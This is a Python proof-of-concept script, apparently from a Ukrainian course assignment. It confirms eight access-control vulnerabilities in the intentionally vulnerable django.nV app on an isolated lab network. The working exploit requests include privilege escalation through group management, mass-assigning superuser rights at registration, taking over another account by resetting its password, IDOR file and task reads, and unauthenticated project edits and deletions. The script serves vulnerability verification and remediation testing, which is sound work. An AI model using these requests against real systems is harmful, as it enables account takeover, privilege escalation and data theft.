"""Підтвердження вразливостей контролю доступу (РГР, варіант 6, django.nV).

Виконується з контейнера attacker в ізольованій мережі стенда проти http://app:8000.
Кожна перевірка V-xx відтворює сценарій як звичайний HTTP-клієнт і фіксує
спостережний доказ (маркер у відповіді). Протокол запит/відповідь кожного кроку
зберігається в results/<phase>/poc/transcripts/, зведення — poc_summary.csv.

На базовій лінії (before) усі вісім перевірок мають дати exploited=yes;
після виправлень (after) ті, що в межах профілю «контроль доступу», — exploited=no.
Усі облікові записи й дані синтетичні; стенд не має маршруту назовні.
"""
from __future__ import annotations

import argparse
import csv
import os
import re
import sys

import requests

BASE = "http://app:8000/taskManager"
RESULTS = "/results"
PW = {"admin": "Stand-admin-2026", "chris": "Stand-chris-2026",
      "ken": "Stand-ken-2026", "dade": "Stand-dade-2026"}

_log = []  # (vuln, step, method, url, status, note)


def new_session():
    return requests.Session()


def csrf(sess, url):
    """Дістає csrfmiddlewaretoken зі сторінки форми (для не-exempt POST)."""
    r = sess.get(url)
    m = re.search(r'name="csrfmiddlewaretoken" value="([^"]+)"', r.text)
    return m.group(1) if m else sess.cookies.get("csrftoken", "")


def rec(vuln, step, resp, note=""):
    _log.append((vuln, step, resp.request.method, resp.request.url,
                 resp.status_code, note))
    return resp


def login(sess, user):
    tok = csrf(sess, BASE + "/login/")
    return sess.post(BASE + "/login/",
                     data={"username": user, "password": PW[user],
                           "csrfmiddlewaretoken": tok}, allow_redirects=False)


# ---------------------------------------------------------------- перевірки
# Кожна повертає (exploited: bool, evidence: str).

def v01_privesc_manage_groups(phase):
    """V-01: team_member додає себе до admin_g через manage_groups."""
    s = new_session()
    login(s, "ken")
    before = rec("V-01", "роль ken до атаки", s.get(BASE + "/profile_view/4"))
    role_before = _role(before.text)
    tok = csrf(s, BASE + "/manage_groups/")
    rec("V-01", "POST додати ken до admin_g",
        s.post(BASE + "/manage_groups/",
               data={"userid": "4", "accesslevel": "admin_g",
                     "csrfmiddlewaretoken": tok}), "accesslevel=admin_g")
    after = rec("V-01", "роль ken після атаки", s.get(BASE + "/profile_view/4"))
    role_after = _role(after.text)
    ok = role_before != "Admin" and role_after == "Admin"
    return ok, f"роль ken: '{role_before}' -> '{role_after}'"


def v02_mass_assignment_register(phase):
    """V-02: реєстрація з is_superuser=1 дає права суперкористувача."""
    s = new_session()
    uname = "mallory_v2"
    tok = csrf(s, BASE + "/register/")
    rec("V-02", "реєстрація з is_superuser=1",
        s.post(BASE + "/register/",
               data={"username": uname, "first_name": "M", "last_name": "L",
                     "email": "m@x.test", "password": "Mallory-2026",
                     "is_superuser": "1", "is_staff": "1",
                     "csrfmiddlewaretoken": tok}), "is_superuser=1&is_staff=1")
    s2 = new_session()
    tok = csrf(s2, BASE + "/login/")
    s2.post(BASE + "/login/", data={"username": uname, "password": "Mallory-2026",
                                    "csrfmiddlewaretoken": tok})
    # has_perm('can_change_group') істинний лише для суперкористувача -> GET дає 200
    r = rec("V-02", "GET manage_groups новоствореним користувачем",
            s2.get(BASE + "/manage_groups/"), "очікуємо форму керування групами")
    ok = "accesslevel" in r.text and "login" not in r.url
    return ok, ("новий користувач бачить форму керування групами (права суперкористувача)"
                if ok else "доступ до керування групами відсутній")


def v03_account_takeover(phase):
    """V-03: ken змінює пароль dade через profile_by_id і входить як dade."""
    s = new_session()
    login(s, "ken")
    newpw = "taken-over-2026"
    rec("V-03", "ken змінює профіль dade (user_id=5)",
        s.post(BASE + "/profile/5",
               data={"username": "dade", "first_name": "Dade", "last_name": "M",
                     "email": "attacker@x.test", "password": newpw}),
        "зміна пароля й e-mail жертви")
    victim = new_session()
    tok = csrf(victim, BASE + "/login/")
    r = rec("V-03", "вхід як dade з паролем атакувальника",
            victim.post(BASE + "/login/",
                        data={"username": "dade", "password": newpw,
                              "csrfmiddlewaretoken": tok}, allow_redirects=False),
            "302 -> /taskManager/ означає успішний вхід")
    ok = r.status_code == 302 and r.headers.get("Location", "").endswith("/taskManager/")
    return ok, f"вхід як dade чужим паролем: {'успіх' if ok else 'відмова'} (HTTP {r.status_code})"


def v04_task_idor(phase):
    """V-04: анонім читає задачу чужого проєкту за task_id."""
    s = new_session()
    r = rec("V-04", "анонімний GET задачі проєкту 2", s.get(BASE + "/2/9/"))
    ok = "login" not in r.url and ("CAKE" in r.text or "task" in r.text.lower()
                                   and r.status_code == 200 and "csrf" not in r.url)
    ok = r.status_code == 200 and "CAKE" in r.text
    return ok, ("анонім бачить назву задачі 'CAKE'" if ok
                else "задача анонімові недоступна")


def v05_file_idor(phase):
    """V-05: анонім завантажує конфіденційний файл чужого проєкту за file_id."""
    s = new_session()
    fid = _confidential_file_id(s)
    r = rec("V-05", f"анонімне завантаження файла id={fid}",
            s.get(BASE + "/download/%d/" % fid))
    ok = r.status_code == 200 and "CONFIDENTIAL synthetic budget" in r.text
    return ok, ("анонім завантажив конфіденційний бюджет проєкту 6" if ok
                else "файл анонімові недоступний")


def v06_project_edit(phase):
    """V-06: анонім змінює назву чужого проєкту."""
    s = new_session()
    marker = "PWNED-by-anon"
    title_before = _edit_title(s, 2)
    tok = csrf(s, BASE + "/2/edit_project/")
    rec("V-06", "анонімний POST зміни проєкту 2",
        s.post(BASE + "/2/edit_project/",
               data={"title": marker, "text": "tampered", "project_priority": "1",
                     "project_duedate": "1893456000", "csrfmiddlewaretoken": tok}),
        "нова назва=%s" % marker)
    title_after = _edit_title(s, 2)
    ok = title_before != marker and title_after == marker
    return ok, f"назва проєкту 2: '{title_before}' -> '{title_after}'"


def v07_project_delete(phase):
    """V-07: анонім видаляє проєкт GET-запитом."""
    victim = new_session()
    login(victim, "dade")
    before = rec("V-07", "дашборд dade до атаки", victim.get(BASE + "/dashboard/"))
    listed_before = "test2" in before.text
    s = new_session()
    rec("V-07", "анонімне видалення проєкту 8 (GET)",
        s.get(BASE + "/8/project_delete/"), "GET без автентифікації")
    after = rec("V-07", "дашборд dade після атаки", victim.get(BASE + "/dashboard/"))
    listed_after = "test2" in after.text
    ok = listed_before and not listed_after
    return ok, f"проєкт 'test2' у дашборді власника: до={listed_before}, після={listed_after}"


def v08_settings_exposure(phase):
    """V-08: анонім переглядає request.META через сторінку налаштувань."""
    s = new_session()
    r = rec("V-08", "анонімний GET /settings/", s.get(BASE + "/settings/"))
    ok = r.status_code == 200 and "DJANGO_SETTINGS_MODULE" in r.text
    return ok, ("анонім бачить змінні оточення сервера (DJANGO_SETTINGS_MODULE)" if ok
                else "сторінку налаштувань анонімові закрито")


# ---------------------------------------------------------------- допоміжне

def _role(html):
    m = re.search(r"Role:\s*</span>\s*([A-Za-z ]+?)\s*</p>", html)
    return m.group(1).strip() if m else "?"


def _edit_title(sess, pid):
    r = sess.get(BASE + "/%d/edit_project/" % pid)
    m = re.search(r'name="title"[^>]*value="([^"]*)"', r.text)
    return m.group(1) if m else "?"


def _confidential_file_id(sess):
    """Шукає id файла punks_budget.txt перебором (демонструє послідовні id)."""
    for fid in range(1, 10):
        r = sess.get(BASE + "/download/%d/" % fid)
        if r.status_code == 200 and "CONFIDENTIAL synthetic budget" in r.text:
            return fid
    return 1


CHECKS = [
    ("V-01", "Підвищення привілеїв через manage_groups", v01_privesc_manage_groups),
    ("V-02", "Масове присвоєння is_superuser під час реєстрації", v02_mass_assignment_register),
    ("V-03", "Захоплення облікового запису через profile_by_id", v03_account_takeover),
    ("V-04", "IDOR: читання чужих задач", v04_task_idor),
    ("V-05", "IDOR: завантаження чужих файлів", v05_file_idor),
    ("V-06", "Відсутня авторизація редагування проєкту", v06_project_edit),
    ("V-07", "Видалення проєкту без авторизації (GET)", v07_project_delete),
    ("V-08", "Розкриття оточення через /settings/", v08_settings_exposure),
]


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--phase", required=True, choices=["before", "after"])
    phase = ap.parse_args().phase
    outdir = os.path.join(RESULTS, phase, "poc")
    tdir = os.path.join(outdir, "transcripts")
    os.makedirs(tdir, exist_ok=True)

    rows = []
    for vid, title, fn in CHECKS:
        _log.clear()
        try:
            ok, evidence = fn(phase)
        except Exception as e:  # noqa: BLE001
            ok, evidence = False, f"помилка виконання: {type(e).__name__}: {e}"
        rows.append([vid, title, "yes" if ok else "no", evidence])
        with open(os.path.join(tdir, "%s.txt" % vid), "w", encoding="utf-8") as fh:
            fh.write(f"{vid}: {title}\nphase={phase}  exploited={'yes' if ok else 'no'}\n"
                     f"доказ: {evidence}\n\nПротокол HTTP:\n")
            for v, step, meth, url, st, note in _log:
                fh.write(f"  [{step}] {meth} {url} -> HTTP {st}"
                         f"{('  (' + note + ')') if note else ''}\n")
        print(f"  {vid} {title}: exploited={'yes' if ok else 'no'} — {evidence}")

    with open(os.path.join(outdir, "poc_summary.csv"), "w",
              encoding="utf-8-sig", newline="") as fh:
        w = csv.writer(fh, delimiter=";")
        w.writerow(["vuln", "title", "exploited", "evidence"])
        w.writerows(rows)
    print(f"  -> {outdir}/poc_summary.csv ({len(rows)} перевірок)")
    exploited = sum(1 for r in rows if r[2] == "yes")
    print(f"  підтверджено експлуатованих: {exploited}/{len(rows)} (фаза {phase})")


if __name__ == "__main__":
    sys.exit(main())
